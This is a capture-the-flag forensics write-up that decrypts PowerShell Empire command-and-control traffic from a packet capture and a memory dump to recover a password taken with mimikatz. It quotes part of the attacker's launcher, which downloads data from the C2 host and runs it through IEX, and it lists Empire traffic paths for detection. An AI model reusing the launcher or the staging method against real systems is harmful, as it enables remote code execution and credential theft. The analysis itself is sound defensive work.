---
title: forensics/the-empire-is-at-risk
platform: HTB
event: swisspost-cybersec
category: forensics
tags: [pcap, memory-dump, empire, c2, rc4, aes, hmac, mimikatz, powershell]
status: solved
difficulty: 4
---

# The Empire is at risk

**Flag:** `HTB{th3_3mp1r3_REDACTED}`

**Difficulty:** 🌶️🌶️🌶️🌶️ (4/5)

**Solve script:** none (manual steps)

## Summary

The input is a zip (password `hackthebox`) with two files: `capture.pcap` (5.8 MB) and `powershell.DMP` (247 MB, a Windows minidump of a PowerShell process).

The capture is between `192.168.1.5` (victim) and `77.74.198.52` (attacker). Port 4444 is a reverse shell: the attacker pasted an Empire launcher into a PowerShell console. Port 8083 is the Empire C2: `GET /news.php` stages the agent, `POST /login/process.php` does the RSA key exchange, and `POST /admin/get.php` and `/news.php` carry the tasking and results.

Empire 2.x stages the agent with RC4 (the staging key is in the launcher), then exchanges a session key over RSA. The session key is a 32-character string used as the AES-256-CBC key and the HMAC-SHA256 key for the C2 traffic. It is not in the capture in clear: the server sends it RSA-encrypted to the agent, so it has to be recovered from the process memory (`powershell.DMP`).

Once the session key is known, every C2 message decrypts: check-in system info, `mimikatz sekurlsa::logonpasswords`, `query user`, `net user /domain`, `ipconfig`, and so on. The flag is the password of `Administrator@corp-dc` in the `credman` section of the mimikatz output.

## Attack chain

1. **Reverse shell on 4444.** The attacker has a PowerShell console on the victim. The 4444 stream carries the victim prompt (`PS C:\Windows\system32>`) and, from the attacker side, the Empire launcher.
2. **Staging on 8083.** The launcher sets the cookie `RYbfHA=PmLsmcRe+Q/gzLQbJmNo6qBFeXg=` and downloads `GET /news.php` (7409 bytes). The body starts with a 4-byte IV, and the rest is RC4-encrypted with `IV + staging_key`. The plaintext is the Empire agent stager (`Start-Negotiate`).
3. **Key exchange.** `Start-Negotiate` generates an RSA-2048 key pair and POSTs the public key (RC4 + AES with the staging key) to `/login/process.php`. The server answers with an RSA-encrypted blob: 16-character nonce + session key. The agent then uses the session key for all C2 traffic.
4. **Tasking and results.** Requests are `IV2(4) + RC4(IV2 + staging_key)(ID + 01 03 00 00 + length) + eb2`, where `eb2 = IV(16) + AES-256-CBC + HMAC-SHA256[0:10]`. Responses are a chain of routing packets: a 20-byte header (4-byte IV + RC4(IV + staging_key) of session ID, language, meta, extra, length) followed by the `eb2` data.
5. **Credential theft.** The tasking runs mimikatz `sekurlsa::logonpasswords`. The result contains the `credman` entry for `Administrator@corp-dc` whose password is the flag.

## Code analysis

none (no source provided)

## Steps

1. Extract the archive:

   ```
   unzip -P hackthebox a21bac8a-25a2-48cb-be6d-351ec6ee6a11.zip -d src
   ```

2. Triage the pcap. The conversations are `192.168.1.5` <-> `77.74.198.52` on 4444 (reverse shell) and 8083 (HTTP C2, with many IIS 404 pages as cover). Reassemble the TCP streams in sequence order.

   Several server streams contain a 6-byte all-zero segment with the same sequence number as the real segment (for example the 284-byte HTTP header of the `/news.php` response). Keep the longer payload for each sequence number.

3. Decode the launcher on 4444. The base64 line is UTF-16LE PowerShell:

   ```
   $K=[System.Text.Encoding]::ASCII.GetBytes('ewtVZiN~5)13Cx.M@oOJyp^G>TRWq(#b');
   ...
   $data=$wc.DownloadData($ser+$t); $iv=$data[0..3]; $data=$data[4..$data.length];
   -join[Char[]](& $R $data ($IV+$K)) | IEX
   ```

   The staging key is `ewtVZiN~5)13Cx.M@oOJyp^G>TRWq(#b`, and the stage is RC4 with `IV + staging_key`.

4. Decrypt the stage from `GET /news.php`. The body is 7409 bytes and starts with IV `1a29d64a`. RC4-decrypting the rest gives the Empire stager (`Start-Negotiate`, `SendMessage`, `GetTask`, `Decrypt-Bytes`, and the RSA key exchange code).

5. Recover the session key from `powershell.DMP`. The stager decrypts the RSA blob in memory, so the 32-character session key is in the dump. A fast way to find it without a full Volatility profile:

   - Take one known C2 message, e.g. the `POST /admin/get.php` body from the capture. The `eb2` part starts at offset 20: `IV(16) + ciphertext + HMAC(10)`.
   - For etype 23-style HMAC verification, test a candidate key `k` with `HMAC-SHA256(k, eb2[:-10])[:10] == eb2[-10:]`.
   - Extract every printable ASCII/UTF-16LE string of length 16, 24 and 32 from the dump and test it.

   Result: `d%~gc_:vhZP+.VHWsolQEz1}ICKma;D@`.

6. Decrypt the C2 traffic with the session key:

   - Requests: `body[20:]` is `eb2`. Verify the HMAC, AES-256-CBC decrypt with the session key and the IV in the first 16 bytes, then base64-decode the payload.
   - Responses: walk the routing packets. Each 20-byte header is `IV(4) + RC4(IV + staging_key)(16 bytes)`. The 16 bytes are session ID (8), language (1), meta (1), extra (2), and the `eb2` length (4, little-endian). The next `length` bytes are `eb2`.

7. Read the decrypted messages. Examples:

   - Check-in: `6486863263721434|http://77.74.198.52:8083|CORP|SatAdministrator|SATELLITE-2341|192.168.1.5|Microsoft Windows 10 Enterprise Evaluation|True|powershell|6660|powershell|5|AMD64`
   - `query user`, `query session`, `net user /domain`, `ipconfig` output.
   - `mimikatz sekurlsa::logonpasswords` output (the large `POST /news.php` message).

8. In the mimikatz output, the `credman` section of the `Administrator` logon shows the flag:

   ```
   credman :
    [00000000]
    * Username : Administrator
    * Domain   : corp-dc
    * Password : HTB{th3_3mp1r3_REDACTED}
   ```

## Sample output

Session key recovery (tested against the HMAC of the first `/admin/get.php` body):

```
$ python3 findkey.py
dmp bytes 259180489
FOUND utf16 'd%~gc_:vhZP+.VHWsolQEz1}ICKma;D@'
```

Decrypted check-in and flag context (flag masked):

```
=== 00049_192.168.1.5_49769-77.74.198.52_8083.bin POST /admin/get.php HTTP/1.1
6486863263721434|http://77.74.198.52:8083|CORP|SatAdministrator|SATELLITE-2341|192.168.1.5|Microsoft Windows 10 Enterprise Evaluation|True|powershell|6660|powershell|5|AMD64
```

```
$ grep -a -B6 -A1 'HTB{' out_00085_*.txt
    * Password : (null)
    ssp :
    credman :
     [00000000]
     * Username : Administrator
     * Domain   : corp-dc
     * Password : HTB{th3_3mp1r3_REDACTED}
```

## Problems hit

- **Retransmission artifact.** The 6-byte zero segment with the same sequence number as the real HTTP header and AS-REP segment breaks naive reassembly. Keeping the longer segment per sequence number fixes it.
- **Staging key vs session key.** The staging key (`ewtVZiN...`) only decrypts the stage. The C2 uses a separate 32-character session key that the server sends RSA-encrypted, so it is not recoverable from the pcap alone.
- **No Volatility profile for the minidump.** Instead of building one, the session key was found by testing candidate strings from the dump against the HMAC of a known message.
- **Routing packets.** The large responses (1.7 MB and 3.6 MB) are chains of 20-byte routing headers followed by `eb2` blobs, not a single `eb2`. They must be parsed packet by packet.
- **Base64 payloads.** The decrypted messages carry base64-encoded command output; the plaintext has to be base64-decoded before it is readable.

## Defense

- Detect Empire-style C2 paths (`/news.php`, `/login/process.php`, `/admin/get.php`) and the cookie pattern on the proxy.
- Alert on PowerShell spawning from a reverse shell, and on `mimikatz`-like LSASS access (Sysmon Event ID 10 with `lsass.exe` as target).
- Use Credential Guard and restrict `SeDebugPrivilege` so a dumped LSASS does not yield plaintext credentials.
- Block outbound traffic from workstations to unknown internet IPs on unusual ports (here 4444 and 8083).
- Rotate credentials and invalidate Kerberos tickets after a credential dump.

## Lessons

- Empire 2.x uses RC4 for staging and an RSA-protected session key for C2. The session key lives in memory, so a pcap plus a process dump is enough to decrypt everything.
- A known-plaintext HMAC check turns "find a 32-byte key in a 250 MB dump" into a quick string scan.
- Large C2 responses can be fragmented into routing packets; parse the headers instead of treating the body as one blob.
- Always look at the reverse shell before the HTTP C2. The launcher there holds the staging key.
